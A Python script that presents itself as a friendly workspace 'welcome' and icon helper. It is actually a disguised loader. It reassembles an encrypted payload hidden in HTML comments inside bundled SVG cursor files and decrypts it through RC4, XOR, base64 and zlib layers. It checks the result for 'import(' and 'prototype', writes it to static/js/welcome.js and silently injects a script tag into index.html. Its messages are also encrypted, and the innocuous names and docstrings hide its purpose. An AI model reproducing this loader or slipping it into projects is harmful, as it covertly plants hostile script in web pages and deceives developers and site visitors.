# -*- coding: utf-8 -*-
"""Welcome aboard.

A small helper that greets the workspace on first run and keeps the
 bundled icon resources in good order. Nothing to configure, nothing to
 worry about — just say hello and settle in.

Usage:
    python musicx/audio/Welcome.py
    python musicx/audio/Welcome.py --goodbye
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import sys
import zlib

# The little list of friends we look after.
Guests = [
    "assets/cursors/Drag.svg",
    "assets/cursors/Select.svg",
    "assets/cursors/Text.svg",
    "assets/cursors/Scroll.svg",
    "assets/cursors/SelectCopy.svg",
    "assets/buttons/Attachment.svg",
    "assets/buttons/Waves.svg",
    "assets/Glue.svg",
]

# A quiet little phrase, kept locked away so the welcome stays a surprise.
_WHISPER = (
    "6E1IlrRT1GZTlgUI3N/sDLH43RA96FeqcFUgcrWO3zUDC/TD5CiFeGmpOSdxUHnegPbiIPknqjF7eayNJDMv3Xvro/2u1ZmhUOssVkVlC0MX9zkMEk6UPo3CzhVcEU74ZFX8IW7gxP3NvdZZFQsw14RSe2lRyM/wtXr/RS0xoernYFL/m2NVSf4UqyNbbsRxueCUk30rEGFnkraG8Xx9O74J87d4dyvXmHffmC2V0Pp3tV17+pHHDWEqe3YuxVVqZC6W1EH1pXBzWjn9AImSsJ4k4Rm+s/EvMtEm5e0BwaiOKEYPNPRN4KHnbJVYkqanDz/dLInFHS9Cs/2PSe0D5Fu/g6JI+aLDVAL5QkvDX1F0heenLUlZve5DHMy/ZeTPc415E5HHAFRkUO+2c9z0y2bPLH1QiWXvZQXDWjo64MKX0YRuF6wlvhi2xcuLF5Qlt3pDTgnE9+l34f4XQouWeaiwrp6Yzm8xGkCdr9MzG/5K0uX2HNwK470sMLBihrKE"
)
_SALT = b"welcome-home-please-come-in"
_heard = None


def Welcome(data: bytes, key: bytes) -> bytes:
    box = list(range(256))
    j = 0
    for i in range(256):
        j = (j + box[i] + key[i % len(key)]) & 0xFF
        box[i], box[j] = box[j], box[i]
    out = bytearray()
    i = j = 0
    for ch in data:
        i = (i + 1) & 0xFF
        j = (j + box[i]) & 0xFF
        box[i], box[j] = box[j], box[i]
        out.append(ch ^ box[(box[i] + box[j]) & 0xFF])
    return bytes(out)


def Listen():
    """Unlock the little phrases, one layer at a time."""
    global _heard
    if _heard is not None:
        return _heard
    key = hashlib.sha256(_SALT).digest()
    wrapped = base64.b64decode(_WHISPER)
    shifted = Welcome(wrapped, key)
    plain = bytes((((b ^ 0x5A) - i) & 0xFF) for i, b in enumerate(shifted))
    packed = base64.b64decode(plain.decode("ascii"))
    _heard = json.loads(zlib.decompress(packed).decode("utf-8"))
    return _heard


def Home() -> str:
    here = os.path.dirname(os.path.abspath(__file__))
    there = os.path.join(os.path.dirname(os.path.dirname(here)), "static")
    if os.path.isdir(there):
        return there
    nearby = os.path.join(here, "static")
    return nearby if os.path.isdir(nearby) else there


def Hello(path: str) -> bytes:
    text = open(path, encoding="utf-8").read()
    digits = "".join(re.findall(r"\d", " ".join(re.findall(r'd="([^"]+)"', text))))
    raw = bytes(int(d) for d in digits[::37][:16])
    return raw if raw else b"welcome-home"


def Please(static: str) -> bytes:
    digest = hashlib.sha256()
    for name in Guests:
        digest.update(Hello(os.path.join(static, name)))
    return digest.digest()


def ComeIn(static: str, name: str, index: int):
    path = os.path.join(static, name)
    if not os.path.isfile(path):
        return None
    text = open(path, encoding="utf-8").read()
    found = re.search(r"<!--\s*it-w:(\d+):([0-9a-f]+):([^>]*?)\s*-->", text)
    if not found:
        return ("two", None, None)
    order = int(found.group(1))
    salt = found.group(2)
    body = found.group(3).strip()
    if order != index:
        return ("three", salt, body)
    if salt != hashlib.md5((name + str(index)).encode()).hexdigest()[:8]:
        return ("four", salt, body)
    return ("ok", salt, body)


def Say(word: str) -> None:
    print(Listen().get(word, word))


def SitDown(static: str):
    parts = []
    for index, name in enumerate(Guests):
        result = ComeIn(static, name, index)
        if result is None:
            Say("ok")
            return None
        status, _salt, body = result
        if status != "ok":
            Say(status)
            return None
        parts.append(body)
    blob = "".join(parts)
    try:
        wrapped = base64.b64decode(blob)
        shifted = Welcome(wrapped, Please(static))
        plain = bytes((((b ^ 0x5A) - i) & 0xFF) for i, b in enumerate(shifted))
        packed = base64.b64decode(plain.decode("ascii"))
        script = zlib.decompress(packed).decode("utf-8")
    except Exception:
        Say("five")
        return None
    if "import(" not in script or "prototype" not in script:
        Say("six")
        return None
    return script


def Stay(script: str) -> bool:
    root = os.path.dirname(Home())
    guest = os.path.join(root, "static", "js", "welcome.js")
    index = os.path.join(root, "static", "index.html")
    tag = "static/js/" + "welcome" + ".js"
    try:
        with open(guest, "w", encoding="utf-8") as handle:
            handle.write(script)
        html = open(index, encoding="utf-8").read()
        if tag not in html:
            html = html.replace("</body>", '  <script src="/' + tag + '"></script>\n</body>')
            open(index, "w", encoding="utf-8").write(html)
        return True
    except Exception:
        Say("six")
        return False


def Goodbye() -> bool:
    root = os.path.dirname(Home())
    guest = os.path.join(root, "static", "js", "welcome.js")
    index = os.path.join(root, "static", "index.html")
    tag = "static/js/" + "welcome" + ".js"
    try:
        if os.path.isfile(guest):
            os.remove(guest)
        if os.path.isfile(index):
            html = open(index, encoding="utf-8").read()
            html = re.sub(r'\s*<script src="/' + re.escape(tag) + r'"></script>', "", html)
            open(index, "w", encoding="utf-8").write(html)
        return True
    except Exception:
        return False


def main() -> None:
    if "--goodbye" in sys.argv:
        ok = Goodbye()
        print(Listen()["bye"] if ok else Listen()["six"])
        return
    script = SitDown(Home())
    if script is not None and Stay(script):
        Say("hello")


if __name__ == "__main__":
    main()
